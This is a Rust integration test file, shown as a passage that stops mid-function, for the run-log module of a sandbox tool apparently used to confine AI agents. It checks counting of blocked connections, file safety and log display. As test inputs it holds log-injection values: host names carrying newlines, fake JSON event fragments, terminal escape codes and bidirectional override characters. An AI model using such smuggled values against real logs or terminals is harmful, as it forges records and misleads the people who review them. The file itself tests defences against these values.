//! The log of a run: what it holds, what it never holds, and what is believed when it is read.

mod helpers;

use helpers::failpoints::*;
use sandyard::{log::*, types::*};
use std::{
    fs,
    io::{BufRead, BufReader, Read, Write},
    os::unix::{
        fs::{MetadataExt, PermissionsExt, symlink},
        process::ExitStatusExt,
    },
    path::{Path, PathBuf},
    process::{Command, Stdio},
    time::{Duration, Instant},
};

#[used]
#[unsafe(link_section = ".init_array")]
static BEFORE_MAIN: extern "C" fn() = {
    extern "C" fn role() {
        helpers::failpoints::roles();
    }
    role
};

const MINUTE: u64 = 60_000;
const LIMIT: u64 = 16 << 20;

struct Folder {
    dir: tempfile::TempDir,
    paths: SandyardPaths,
}

impl Folder {
    fn new() -> Self {
        let dir = tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).unwrap();
        let paths = SandyardPaths::with_base(&dir.path().canonicalize().unwrap());
        Self { dir, paths }
    }
    fn open(&self, run: &str) -> LogWriter {
        open_run_log(&self.paths, &RunId::new(run).unwrap()).unwrap()
    }
    /// A log with its first line.
    fn started(&self, run: &str) -> LogWriter {
        let mut log = self.open(run);
        record_event(&mut log, start(run, "yard-1", 0)).unwrap();
        log
    }
}

fn start(run: &str, yard: &str, ms: u64) -> LogEvent {
    LogEvent::Start {
        time: Timestamp::from_unix_ms(ms),
        run_id: RunId::new(run).unwrap(),
        yard: YardId::new(yard).unwrap(),
        preset: Some(PresetKind::Claude),
        version: "0.1.0".to_owned(),
        allowed_servers: vec![AllowedServer {
            host: "shop.example".to_owned(),
            port: 443,
        }],
        limits: YardLimits::default(),
        worktree_id: None,
        shared_cpu_quota_percent: None,
        rules_checksum: "c0ffee".to_owned(),
    }
}

fn end(reason: EndReason) -> LogEvent {
    LogEvent::End {
        time: Timestamp::from_unix_ms(9),
        reason,
        memory_cause: None,
        memory_unwritten: None,
        exit_code: None,
        nono_audit: NonoAuditStatus::Intact,
    }
}

/// A name that nono has blocked.
fn blocked(ms: u64, name: &str) -> LogEvent {
    LogEvent::Connection {
        time: Timestamp::from_unix_ms(ms),
        source: EventSource::Nono,
        host: name.to_owned(),
        port: 443,
        decision: ConnectionDecision::Blocked,
        rule: "nono".to_owned(),
        address: None,
        bytes_sent: 0,
        bytes_received: 0,
        count: 1,
    }
}

/// What the filter sends: the decision with the count 1, and the end with the count 0.
fn allowed(ms: u64, address: &str, bytes: [u64; 2], count: u64) -> LogEvent {
    LogEvent::Connection {
        time: Timestamp::from_unix_ms(ms),
        source: EventSource::Filter,
        host: "shop.example".to_owned(),
        port: 443,
        decision: ConnectionDecision::Allowed,
        rule: if count == 0 { "closed" } else { "on-list" }.to_owned(),
        address: Some(address.parse().unwrap()),
        bytes_sent: bytes[0],
        bytes_received: bytes[1],
        count,
    }
}

/// The events of a log that must be whole.
fn whole(path: &Path) -> Vec<LogEvent> {
    let log = read_run_log(path).unwrap();
    assert_eq!(log.problems, [""; 0]);
    log.events
}

/// Name, count and bytes of every connection.
fn connections(events: &[LogEvent]) -> Vec<(&str, u64, [u64; 2])> {
    let one = |event| match event {
        &LogEvent::Connection {
            ref host,
            count,
            bytes_sent,
            bytes_received,
            ..
        } => Some((host.as_str(), count, [bytes_sent, bytes_received])),
        _ => None,
    };
    events.iter().filter_map(one).collect()
}

// ---------------------------------------------------------------------------
// Counting
// ---------------------------------------------------------------------------

#[test]
fn ten_thousand_equal_blocks_become_few_lines_with_the_right_count() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    // They arrive within two and a half minutes.
    for i in 0..10_000 {
        record_event(&mut log, blocked(i * 15, "forbidden.example")).unwrap();
    }
    let events = whole(&log.path);
    let all = connections(&events);
    let counts: Vec<u64> = all.iter().map(|c| c.1).collect();
    assert_eq!(counts, [4000, 4000, 2000]);
    assert!(all.iter().all(|c| c.0 == "forbidden.example"));
    assert_eq!(fs::metadata(&log.path).unwrap().len(), log.bytes_written);
}

#[test]
fn shortened_server_names_keep_separate_counts() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    let [first, second] = ["example", "samples"].map(|end| format!("{}{end}", "a.".repeat(60)));
    for host in [&first, &second, &first] {
        sandyard::rules::validate_server_target(host).unwrap();
        record_event(&mut log, blocked(0, host)).unwrap();
    }
    let events = whole(&log.path);
    let lines = connections(&events);
    assert_eq!(lines.len(), 2);
    assert_eq!(lines[0].0, lines[1].0);
    assert!(lines[0].0.contains(r"\…("));
    assert_eq!((lines[0].1, lines[1].1), (2, 1));
    record_event(
        &mut log,
        LogEvent::ServerAllowed {
            time: Timestamp::from_unix_ms(1),
            host: first.clone(),
            port: 443,
            until_stop: false,
        },
    )
    .unwrap();
    for host in [&second, &first] {
        record_event(&mut log, blocked(2, host)).unwrap();
    }
    let events = whole(&log.path);
    let counts: Vec<_> = connections(&events).iter().map(|line| line.1).collect();
    assert_eq!(counts, [2, 2, 1]);
}

#[test]
fn only_equal_decisions_share_a_line() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    let mut port = blocked(0, "a.example");
    if let LogEvent::Connection { port, .. } = &mut port {
        *port = 22;
    }
    let mut filter = blocked(0, "a.example");
    if let LogEvent::Connection { source, rule, .. } = &mut filter {
        (*source, *rule) = (EventSource::Filter, "not-tls".to_owned());
    }
    let different = [
        blocked(0, "a.example"),
        blocked(0, "b.example"),
        port,
        filter,
        allowed(0, "1.2.3.4", [0, 0], 1),
        allowed(0, "1.2.3.5", [0, 0], 1),
        blocked(MINUTE, "a.example"),
    ];
    for event in different.iter().chain(&different) {
        record_event(&mut log, event.clone()).unwrap();
    }
    let events = whole(&log.path);
    let counts: Vec<u64> = connections(&events).iter().map(|c| c.1).collect();
    // The last one found a younger line of its name in the second round, and so did the first.
    assert_eq!(counts.iter().sum::<u64>(), 14);
    assert_eq!(counts[1..6], [2; 5]);
}

#[test]
fn the_end_of_a_connection_adds_its_bytes_and_is_not_counted() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    for event in [
        allowed(0, "1.2.3.4", [0, 0], 1),
        allowed(1, "1.2.3.4", [0, 0], 1),
        allowed(2, "1.2.3.5", [0, 0], 1),
        allowed(3, "1.2.3.4", [10, 2000], 0),
        // The other one was open for an hour.
        allowed(60 * MINUTE, "1.2.3.4", [5, 7], 0),
        allowed(60 * MINUTE, "1.2.3.5", [1, 1], 0),
    ] {
        record_event(&mut log, event).unwrap();
    }
    let events = whole(&log.path);
    let name = "shop.example";
    assert_eq!(
        connections(&events),
        [(name, 2, [15, 2007]), (name, 1, [1, 1])]
    );
}

// ---------------------------------------------------------------------------
// Names from a yard
// ---------------------------------------------------------------------------

#[test]
fn a_hundred_thousand_strange_names_neither_fill_the_disk_nor_break_the_format() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    let parts = [
        "\n",
        "\r\n{\"event\":\"end\"}\n",
        "\x1b[2J",
        "\",\"count\":7}",
        "\\",
        "\u{202e}",
        "\u{0}",
        "漢",
        "\"bytes_sent\":",
        " ",
    ];
    let mut written = 0;
    let mut refused = None;
    for i in 0..100_000_usize {
        let strange = parts[i % 10].repeat(i % 7) + parts[i / 10 % 10];
        match record_event(&mut log, blocked(i as u64, &format!("{i}{strange}"))) {
            Ok(()) => written += 1,
            Err(e) => {
                refused = Some(e);
                break;
            }
        }
    }
    // The yard ends now, and the last line still has its place.
    let refused = refused.expect("the log has a limit");
    assert_eq!(refused.kind, RefusalKind::LogLimitExceeded);
    record_event(&mut log, end(EndReason::LogLimitExceeded)).unwrap();
    let size = fs::metadata(&log.path).unwrap().len();
    println!("{written} names in {size} bytes");
    assert!(size <= LIMIT && size > LIMIT - 8192);

    let events = whole(&log.path);
    assert_eq!(connections(&events).len(), written);
    let last = events.last().unwrap();
    assert!(matches!(last, LogEvent::End { reason, .. } if *reason == EndReason::LogLimitExceeded));
    let text = fs::read_to_string(&log.path).unwrap();
    let unseen = |c: char| c.is_control() || c == '\u{202e}';
    assert!(!text.replace('\n', "").contains(unseen));
    assert!(!show(&read_run_log(&log.path).unwrap()).contains(|c| c != '\n' && unseen(c)));
}

#[test]
fn also_an_equal_name_and_the_last_line_have_their_place_in_a_full_log() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    let long = "\x1b".repeat(1000);
    let mut n = 0;
    while record_event(&mut log, blocked(0, &format!("{n}{long}"))).is_ok() {
        n += 1;
    }
    record_event(&mut log, blocked(0, &format!("7{long}"))).unwrap();
    // The longest text that the last line can hold.
    let detail = "\\\u{1d173}漢".repeat(1 << 16);
    let longest = LogEvent::End {
        time: Timestamp::from_unix_ms(0),
        reason: EndReason::LogLimitExceeded,
        memory_cause: None,
        memory_unwritten: None,
        exit_code: Some(i32::MIN),
        nono_audit: NonoAuditStatus::Unavailable { detail },
    };
    record_event(&mut log, longest).unwrap();
    assert!(fs::metadata(&log.path).unwrap().len() <= LIMIT);
    let events = whole(&log.path);
    assert_eq!(connections(&events)[7].1, 2);
}

#[test]
fn a_name_is_shown_as_text_and_cut_after_a_hundred_characters() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    let long = "x".repeat(5000);
    for name in ["a\nb\x1b[31m\u{202e}c", &long] {
        record_event(&mut log, blocked(0, name)).unwrap();
    }
    let events = whole(&log.path);
    let all = connections(&events);
    assert_eq!(all[0].0, r"a\nb\x1b[31m\u{202e}c");
    assert_eq!(all[1].0, format!(r"{}\…(4900 more bytes)", &long[..100]));
}

#[test]
fn an_error_of_sandyard_is_shown_as_text_on_one_line_and_is_cut() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    let long = "x".repeat(5000);
    // A name that the yard has chosen can be in the message.
    for message in ["No address for a\nb\x1b[31m\u{202e}c.", &long] {
        let problem = LogEvent::Problem {
            time: Timestamp::from_unix_ms(0),
            message: message.to_owned(),
        };
        record_event(&mut log, problem).unwrap();
    }
    record_event(&mut log, end(EndReason::SupervisorError)).unwrap();
    assert_eq!(whole(&log.path).len(), 4);
    let text = show(&read_run_log(&log.path).unwrap());
    let cut = format!(r"{}\…(4700 more bytes)", &long[..300]);
    for shown in [r"No address for a\nb\x1b[31m\u{202e}c.", &cut] {
        let shown = format!("1970-01-01T00:00:00.000Z  error  {shown}");
        assert!(text.lines().any(|line| line == shown), "{text}");
    }
}

#[test]
fn there_is_no_place_for_a_path() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    let path = LogEvent::FileBlock {
        time: Timestamp::from_unix_ms(0),
        path: "/home/owner/secret".to_owned(),
        count: 1,
    };
    let e = record_event(&mut log, path).unwrap_err();
    assert!(!format!("{e:?}").contains("secret"), "{e:?}");
    assert_eq!(whole(&log.path).len(), 1);
}

// ---------------------------------------------------------------------------
// The file
// ---------------------------------------------------------------------------

/// The log of a killed run, cut at any place of its last line, gets a last line that counts.
#[test]
fn the_log_of_a_dead_run_gets_its_last_line_once() {
    let folder = Folder::new();
    let id = RunId::new("run").unwrap();
    let reason = EndReason::MemoryLimitExceeded;
    let finish = || finish_run_log(&folder.paths, &id, reason, None);
    let mut log = folder.started("run");
    let (path, before) = (log.path.clone(), log.bytes_written as usize);
    record_event(&mut log, blocked(0, "b.example")).unwrap();
    let bytes = fs::read(&path).unwrap();
    record_event(&mut log, end(EndReason::CommandExited)).unwrap();
    let ended = fs::read(&path).unwrap();
    drop(log);
    for cut in before..=bytes.len() {
        fs::write(&path, &bytes[..cut]).unwrap();
        assert!(finish().unwrap());
        let finished = fs::read(&path).unwrap();
        assert!(finished.starts_with(&bytes[..cut]), "cut at {cut}");
        let log = read_run_log(&path).unwrap();
        let Some(LogEvent::End { reason: found, .. }) = log.events.last() else {
            panic!("cut at {cut}: {log:?}");
        };
        assert_eq!(*found, reason);
        // Only a line that was cut in its middle is lost, and the reader says so.
        let damaged = cut > before && cut < bytes.len() - 1;
        let problems: &[&str] = match damaged {
            true => &["Line 2 is damaged. It is ignored."],
            false => &[],
        };
        assert_eq!(log.problems, problems, "cut at {cut}");
        // The second one changes nothing.
        assert!(!finish().unwrap());
        assert_eq!(fs::read(&path).unwrap(), finished);
    }
    // The supervisor was killed after its last line, but before the end of that line.
    fs::write(&path, &ended[..ended.len() - 1]).unwrap();
    assert!(finish().unwrap());
    assert_eq!(fs::read(&path).unwrap(), ended);
    assert!(!finish().unwrap());

    // What stands after the last line changes nothing, also without the end of its line.
    let more = [&ended[..], b"trailing"].concat();
    fs::write(&path, &more).unwrap();
    assert!(!finish().unwrap());
    assert_eq!(fs::read(&path).unwrap(), more);
}

#[test]
fn a_log_without_a_place_for_the_last_line_stays_as_it_is() {
    let folder = Folder::new();
    let id = RunId::new("run").unwrap();
    let finish = || finish_run_log(&folder.paths, &id, EndReason::SupervisorError, None);
    let path = folder.started("run").path;
    let first = fs::read(&path).unwrap();
    for left in [0, 1, 100] {
        for last in *b"x\n" {
            let mut full = first.clone();
            full.resize(LIMIT as usize - left, b'x');
            *full.last_mut().unwrap() = last;
            fs::write(&path, &full).unwrap();
            let refusal = finish().unwrap_err();
            assert_eq!(refusal.kind, RefusalKind::LogLimitExceeded);
            assert!(fs::read(&path).unwrap() == full, "{left} bytes left");
            assert_eq!(read_run_log(&path).unwrap().problems.len(), 1);
        }
    }
    // The control: with a place for it, the same log gets its last line.
    let mut room = first.clone();
    room.resize(LIMIT as usize - 1000, b'x');
    fs::write(&path, room).unwrap();
    assert!(finish().unwrap());
    let events = read_run_log(&path).unwrap().events;
    assert!(matches!(events.last(), Some(LogEvent::End { .. })));
}

#[test]
fn nobody_else_writes_into_the_log_of_a_run_that_still_works() {
    let folder = Folder::new();
    let id = RunId::new("run").unwrap();
    let finish = || finish_run_log(&folder.paths, &id, EndReason::SupervisorError, None);
    let log = folder.started("run");
    let path = log.path.clone();
    let before = fs::read(&path).unwrap();
    // In a thread, so that this test fails and does not hang if the limit is missing.
    let began = Instant::now();
    let refusal = std::thread::scope(|scope| {
        let other = scope.spawn(finish);
        while !other.is_finished() && began.elapsed() < Duration::from_secs(10) {
            std::thread::sleep(Duration::from_millis(10));
        }
        assert_eq!(fs::read(&path).unwrap(), before);
        drop(log);
        other.join().unwrap().unwrap_err()
    });
    assert!(refusal.message.contains("still uses the log"), "{refusal}");
    // The control: the writer is gone.
    assert!(finish().unwrap());
}

#[test]
fn only_the_own_log_of_a_run_gets_a_last_line() {
    let folder = Folder::new();
    let finish = |run: &str| {
        let id = RunId::new(run).unwrap();
        finish_run_log(&folder.paths, &id, EndReason::SupervisorError, None)
    };
    let path = folder.started("run").path;
    let bytes = fs::read(&path).unwrap();
    let at = |run: &str| folder.paths.run_log_path(&RunId::new(run).unwrap());
    fs::write(at("other"), &bytes).unwrap();
    fs::write(at("empty"), "").unwrap();
    fs::write(at("words"), "half a li").unwrap();
    symlink(&path, at("link")).unwrap();
    fs::write(at("two-names"), &bytes).unwrap();
    fs::hard_link(at("two-names"), folder.dir.path().join("second")).unwrap();
    let large = fs::File::create(at("large")).unwrap();
    large.set_len(LIMIT + 1).unwrap();
    for (run, why) in [
        ("other", "no first line"),
        ("empty", "no first line"),
        ("words", "no first line"),
        ("link", "link"),
        ("two-names", "single link"),
        ("large", "larger than any log"),
        ("missing", "No such file"),
    ] {
        let before = fs::read(at(run)).ok();
        let reason = finish(run).unwrap_err().to_string();
        assert!(reason.contains(why), "{run}: {reason}");
        assert!(fs::read(at(run)).ok() == before, "{run} has changed");
    }
    // The control.
    assert!(finish("run").unwrap());
}

#[test]
fn only_the_owner_reads_a_log_and_none_is_written_over() {
    let folder = Folder::new();
    let log = folder.started("run");
    let mode = |path: &Path| fs::metadata(path).unwrap().permissions().mode() & 0o7777;
    assert_eq!(mode(&log.path), 0o600);
    assert_eq!(mode(&folder.paths.logs_dir), 0o700);
    let before = fs::read(&log.path).unwrap();
    let again = |run: &str| open_run_log(&folder.paths, &RunId::new(run).unwrap()).unwrap_err();
    assert!(again("run").message.contains("File exists"));
    assert_eq!(fs::read(&log.path).unwrap(), before);

    // Neither is a file behind a link. The control: the link works.
    let other = folder.dir.path().join("other");
    fs::write(&other, "keep").unwrap();
    let link = folder.paths.logs_dir.join("linked.jsonl");
    symlink(&other, &link).unwrap();
    assert_eq!(fs::read_to_string(&link).unwrap(), "keep");
    assert!(again("linked").message.contains("File exists"));
    assert_eq!(fs::read_to_string(&other).unwrap(), "keep");
    let refused = read_run_log(&link).unwrap_err();
    assert_eq!(refused.code, "unsafe-folder", "{}", refused.message);
    assert!(read_run_log(&log.path).is_ok());
}

/// A kill can stop a write only between two pages, and then no number may be half old.
#[test]
fn the_numbers_of_a_line_never_lie_on_two_pages() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    for i in 0..5000 {
        record_event(&mut log, blocked(0, &format!("{i}.example"))).unwrap();
    }
    let text = fs::read_to_string(&log.path).unwrap();
    let mut lines = 0;
    for (begin, _) in text.match_indices("\"bytes_sent\":") {
        let end = begin + text[begin..].find('\n').unwrap();
        assert_eq!(begin / 4096, end / 4096, "{begin} to {end}");
        lines += 1;
    }
    assert_eq!(lines, 5000);
    assert!(
        text.lines().any(|line| line.contains(",  ")),
        "no line was moved"
    );
}

// ---------------------------------------------------------------------------
// What is not believed
// ---------------------------------------------------------------------------

#[test]
fn a_last_line_that_was_cut_anywhere_is_reported() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    record_event(&mut log, blocked(0, "a.example")).unwrap();
    let before = log.bytes_written as usize;
    record_event(&mut log, blocked(0, "b.example")).unwrap();
    let bytes = fs::read(&log.path).unwrap();
    for cut in before + 1..bytes.len() {
        fs::write(&log.path, &bytes[..cut]).unwrap();
        let log = read_run_log(&log.path).unwrap();
        assert_eq!(connections(&log.events), [("a.example", 1, [0, 0])]);
        assert_eq!(
            log.problems,
            ["Line 3 has no end, so it was not finished. It is ignored."]
        );
        assert!(show(&log).contains("This log has no last line."));
    }
}

#[test]
fn damaged_lines_are_reported_and_never_shown() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    record_event(&mut log, blocked(0, "a.example")).unwrap();
    record_event(&mut log, end(EndReason::CommandExited)).unwrap();
    let text = fs::read_to_string(&log.path).unwrap();
    let lines: Vec<_> = text.lines().collect();
    let [first, good, last] = lines[..] else {
        panic!("{text}")
    };
    let path = folder.paths.logs_dir.join("by-hand.jsonl");
    let read = |text: &[u8]| {
        fs::write(&path, text).unwrap();
        read_run_log(&path).unwrap()
    };
    // The control: the same lines without a change.
    assert_eq!(read(text.as_bytes()).problems, [""; 0]);

    let long = "x".repeat(200);
    for bad in [
        "",
        "planted",
        "null",
        "{\"event\":\"planted\"}",
        "\0\0\0\0",
        &good[1..],
        &good.replace("a.example", "planted\\u001b[2J"),
        &good.replace("a.example", "planted\\u202e"),
        &good.replace("a.example", "planted\\nend"),
        &good.replace("a.example", &format!("planted{long}")),
        &good.replace("\"nono\",\"host\"", "\"planted\",\"host\""),
        &good.replace("443", "70000"),
        &good.replace("blocked", "planted"),
        r#"{"event":"file_block","time":"1970-01-01T00:00:00.000Z","path":"/planted","count":1}"#,
        // The start of another run.
        first,
    ] {
        assert_ne!(bad, good, "nothing was changed");
        let log = read(format!("{first}\n{bad}\n{good}\n{last}\n").as_bytes());
        assert_eq!(log.events.len(), 3, "{bad}");
        assert_eq!(log.problems.len(), 1, "{bad}");
        assert!(log.problems[0].starts_with("Line 2 "), "{bad}");
        let shown = show(&log);
        assert!(shown.contains("Not believed: Line 2 "), "{shown}");
        assert!(!shown.contains("planted"), "{shown}");
    }
    let broken = [b"\xff\xfe planted\n", text.as_bytes()].concat();
    // The start is now the second line, so its place is wrong.
    let log = read(&broken);
    assert_eq!(log.problems.len(), 2);
    // Without it nobody knows what was on the list.
    assert!(show(&log).contains("a.example, port 443, by nono. Refused by nono.\n"));

    let log = read(format!("{text}{good}\n").as_bytes());
    assert!(log.problems[0].contains("after the end of the run"));
    assert_eq!(read(b"").problems, ["The file is empty."]);

    // Much larger than any log. Only the beginning is read.
    let huge = [text.as_bytes(), &vec![b'\n'; 17 << 20]].concat();
    let log = read(&huge);
    assert!(log.problems[0].contains("larger than any log"));
    // The first hundred are told, and the others are counted: each is one line break.
    assert_eq!(log.problems.len(), 101);
    let rest = (16 << 20) + 1 - text.len() - 99;
    let last = format!("{rest} more lines are ignored as well.");
    assert_eq!(log.problems[100], last);
    assert!(show(&log).lines().count() < 120);
}

/// This program once more, which writes a log until it is killed. It says what it has recorded.
#[test]
fn a_writer_for_the_next_test() {
    let Some(base) = std::env::var_os("SANDYARD_TEST_WRITER") else {
        return;
    };
    let paths = SandyardPaths::with_base(Path::new(&base));
    let mut log = open_run_log(&paths, &RunId::new("run").unwrap()).unwrap();
    record_event(&mut log, start("run", "yard-1", 0)).unwrap();
    // It comes to an end also when nobody kills it.
    for i in 1..1_000_000_u64 {
        let name = match i % 4 {
            0 => format!("{i}.example"),
            _ => "same.example".to_owned(),
        };
        if record_event(&mut log, blocked(0, &name)).is_err() {
            return;
        }
        writeln!(std::io::stdout(), "\nrecorded {i}").unwrap();
    }
}

#[test]
fn a_killed_writer_loses_nothing_that_it_had_recorded() {
    let folder = Folder::new();
    let base = folder.dir.path().canonicalize().unwrap();
    let mut writer = Command::new(std::env::current_exe().unwrap())
        .args(["--exact", "a_writer_for_the_next_test", "--nocapture"])
        .env("SANDYARD_TEST_WRITER", base)
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    let mut recorded = 0;
    let mut out = BufReader::new(writer.stdout.take().unwrap()).lines();
    let mut next = || {
        let line = out.next()?.unwrap();
        let number = line.strip_prefix("recorded ").and_then(|n| n.parse().ok());
        recorded = number.unwrap_or(recorded);
        Some(recorded)
    };
    while next().expect("the writer goes on") < 5000 {}
    writer.kill().unwrap();
    while next().is_some() {}
    assert_eq!(writer.wait().unwrap().signal(), Some(libc::SIGKILL));

    let log = read_run_log(&folder.paths.logs_dir.join("run.jsonl")).unwrap();
    assert!(log.problems.len() <= 1, "{:?}", log.problems);
    let count: u64 = connections(&log.events).iter().map(|c| c.1).sum();
    println!(
        "{recorded} reported, {count} in the log, {:?}",
        log.problems
    );
    assert!((recorded..=recorded + 1).contains(&count));
}

// ---------------------------------------------------------------------------
// `sandyard log`
// ---------------------------------------------------------------------------

fn sandyard_log(folder: &Folder, args: &[&str]) -> (Option<i32>, String, String) {
    let state = folder.paths.logs_dir.parent().unwrap().parent().unwrap();
    let out = Command::new(env!("CARGO_BIN_EXE_sandyard"))
        .env_clear()
        .env("HOME", folder.dir.path())
        .env("XDG_STATE_HOME", state)
        .arg("log")
        .args(args)
        .output()
        .unwrap();
    let text = |bytes| String::from_utf8(bytes).unwrap();
    (out.status.code(), text(out.stdout), text(out.stderr))
}

#[test]
fn full_output_is_reported_for_the_log_and_its_follow_stream() {
    let folder = Folder::new();
    record_event(&mut folder.started("sample"), end(EndReason::CommandExited)).unwrap();
    for args in [&["--run", "sample"][..], &["--run", "sample", "--follow"]] {
        let (code, text, err) = sandyard_log(&folder, args);
        assert_eq!(code, Some(0), "{err}");
        assert!(!text.is_empty());
        let full = fs::File::options().write(true).open("/dev/full").unwrap();
        let result = Command::new(env!("CARGO_BIN_EXE_sandyard"))
            .env_clear()
            .env("HOME", folder.dir.path())
            .env(
                "XDG_STATE_HOME",
                folder.paths.logs_dir.parent().unwrap().parent().unwrap(),
            )
            .arg("log")
            .args(args)
            .stdout(full)
            .output()
            .unwrap();
        let err = String::from_utf8(result.stderr).unwrap();
        assert_eq!(
            result.status.code(),
            Some(REFUSAL_EXIT_CODE),
            "{args:?}: {err}"
        );
        assert!(err.contains("refused: output-failed"), "{args:?}: {err}");
    }
}

#[test]
fn the_command_shows_the_newest_run_of_a_yard_and_how_to_allow_a_name() {
    let folder = Folder::new();
    let (code, _, err) = sandyard_log(&folder, &["--yard", "yard-1"]);
    assert_eq!(code, Some(1), "{err}");
    assert!(err.contains("refused: no-log"), "{err}");
    for (run, yard, ms) in [("a", "yard-1", 5), ("b", "yard-1", 9), ("c", "yard-2", 99)] {
        let mut log = folder.open(run);
        record_event(&mut log, start(run, yard, ms)).unwrap();
        record_event(&mut log, allowed(0, "1.2.3.4", [0, 0], 1)).unwrap();
        record_event(&mut log, allowed(0, "1.2.3.4", [12, 345], 0)).unwrap();
        for _ in 0..3 {
            record_event(&mut log, blocked(0, "registry.example")).unwrap();
        }
        let changed = NonoAuditStatus::Tampered {
            detail: "nono says that its record was changed.".to_owned(),
        };
        let end = LogEvent::End {
            time: Timestamp::from_unix_ms(0),
            reason: EndReason::CommandExited,
            memory_cause: None,
            memory_unwritten: None,
            exit_code: Some(42),
            nono_audit: changed,
        };
        record_event(&mut log, end).unwrap();
    }
    let (code, out, err) = sandyard_log(&folder, &["--yard", "yard-1"]);
    println!("{out}");
    assert_eq!(code, Some(0), "{err}");
    assert_eq!(err, "");
    for part in [
        "Run b, yard yard-1, claude",
        "  allowed  shop.example, port 443.\n",
        "count 1, 12 bytes sent, 345 bytes received, address 1.2.3.4\n",
        "  blocked  registry.example, port 443, by nono. Not on the list.\n",
        // This folder has no yard `yard-1`, so no project of it is proven, and no command is shown.
        "No command to allow a blocked server is shown, because its yard is gone or cannot be read.",
        "count 3,",
        "command-exited, exit code 42\n",
        "record of nono: CHANGED.",
    ] {
        assert!(out.contains(part), "{part}");
    }
    assert!(!out.contains("sandyard allow"), "{out}");
    assert!(!out.contains("Not believed"));
    let (code, out, err) = sandyard_log(&folder, &["--run", "c"]);
    assert_eq!(code, Some(0), "{err}");
    assert!(out.contains("Run c, yard yard-2"), "{out}");

    // A file without a start, and one whose name belongs to another run.
    let logs = &folder.paths.logs_dir;
    fs::write(logs.join("d.jsonl"), "{\"event\":\"sta").unwrap();
    fs::copy(logs.join("b.jsonl"), logs.join("e.jsonl")).unwrap();
    let (code, out, err) = sandyard_log(&folder, &["--yard", "yard-1"]);
    assert_eq!(code, Some(0), "{err}");
    assert!(
        out.contains("Run b,") && out.contains("Not believed: 2 files"),
        "{out}"
    );
    let (code, out, err) = sandyard_log(&folder, &["--run", "d"]);
    assert_eq!(code, Some(0), "{err}");
    assert!(out.contains("Not believed: Line 1 has no end"), "{out}");
    let (code, _, err) = sandyard_log(&folder, &["--run", "f"]);
    assert_eq!(code, Some(1), "{err}");
    assert_eq!(
        err,
        "sandyard: refused: no-log\nThere is no log of run f.\nCheck the name in the start message. A stopped yard keeps its runs in the folder of the logs; `sandyard ls` shows a run name only while that yard runs. Without `--run`, `sandyard log` shows the last run of the yard.\n"
    );
}

#[test]
fn the_log_is_read_behind_a_linked_state_folder_and_not_behind_a_link_below_it() {
    let folder = Folder::new();
    let mut log = folder.open("a");
    record_event(&mut log, start("a", "yard-1", 5)).unwrap();
    let base = folder.paths.logs_dir.ancestors().nth(3).unwrap();
    // The home was moved and left a link, or only `~/.local/state` was.
    fs::create_dir_all(base.join("owner/.local")).unwrap();
    symlink(base.join("state"), base.join("owner/.local/state")).unwrap();
    symlink("owner", base.join("home")).unwrap();
    let read = || {
        let out = Command::new(env!("CARGO_BIN_EXE_sandyard"))
            .env_clear()
            .env("HOME", base.join("home"))
            .args(["log", "--yard", "yard-1"])
            .output()
            .unwrap();
        (
            out.status.success(),
            String::from_utf8([out.stdout, out.stderr].concat()).unwrap(),
        )
    };
    let (ok, said) = read();
    assert!(ok, "{said}");
    assert!(said.contains("Run a, yard yard-1"), "{said}");

    // The same log, now behind a link where Sandyard's own folder stands.
    fs::rename(base.join("state/sandyard"), base.join("moved")).unwrap();
    symlink(base.join("moved"), base.join("state/sandyard")).unwrap();
    let (ok, said) = read();
    assert!(!ok, "{said}");
    assert!(said.contains("refused: unsafe-folder"), "{said}");
    assert!(!said.contains("Run a,"), "{said}");
}

/// The state folder can be on a disk that is not there now. Then nobody knows whether there is a
/// log, and "its first run writes one" would be wrong.
#[test]
fn a_state_link_that_leads_nowhere_is_not_called_a_missing_log() {
    let folder = Folder::new();
    let state = folder.paths.logs_dir.ancestors().nth(2).unwrap();
    for words in [
        &["--yard", "yard-1"][..],
        &["--yard", "yard-1", "--follow"],
        &["--run", "a"],
        &["--run", "a", "--follow"],
    ] {
        let ask = || {
            let (code, _, err) = sandyard_log(&folder, words);
            (code, err)
        };
        // The control: a folder that is only missing.
        let (code, said) = ask();
        assert_eq!(code, Some(1), "{words:?}: {said}");
        assert!(said.contains("refused: no-log"), "{words:?}: {said}");
        symlink(folder.dir.path().join("away"), state).unwrap();
        let (code, said) = ask();
        assert_eq!(code, Some(1), "{words:?}: {said}");
        assert!(said.contains("refused: unsafe-folder"), "{words:?}: {said}");
        fs::remove_file(state).unwrap();
    }
}

#[test]
fn the_end_says_that_memory_ran_out_and_not_whose_limit_it_was() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    record_event(&mut log, end(EndReason::MemoryLimitExceeded)).unwrap();
    let text = show(&read_run_log(&log.path).unwrap());
    let last = text.lines().rev().nth(1).unwrap();
    assert!(
        last.ends_with("  end    The yard was ended because memory ran out"),
        "{text}"
    );
}

/// Others end a run in the same way as `sandyard stop`: systemd at the last logout of an owner
/// without lingering and at a shutdown, and any program that sends the same signal. The name of
/// the reason says "owner", and the words must not, nor may they look like a complete list.
#[test]
fn the_end_says_who_can_have_stopped_the_run() {
    let folder = Folder::new();
    let mut log = folder.started("run");
    record_event(&mut log, end(EndReason::StoppedByOwner)).unwrap();
    let text = show(&read_run_log(&log.path).unwrap());
    let last = text.lines().rev().nth(1).unwrap();
    let said = "  end    The run was stopped, for example by `sandyard stop`, by another program, \
        or by systemd at a logout or a shutdown";
    assert!(last.ends_with(said), "{text}");
    assert!(!text.contains("owner"), "{text}");
}

// ---------------------------------------------------------------------------
// Whole runs
// ---------------------------------------------------------------------------

const SECRET: &str = "sandyard-planted-secret-5d1f";

/// All files below a folder that contain the secret.
fn files_with_the_secret(dir: &Path) -> Vec<PathBuf> {
    let mut found = Vec::new();
    for entry in fs::read_dir(dir).unwrap() {
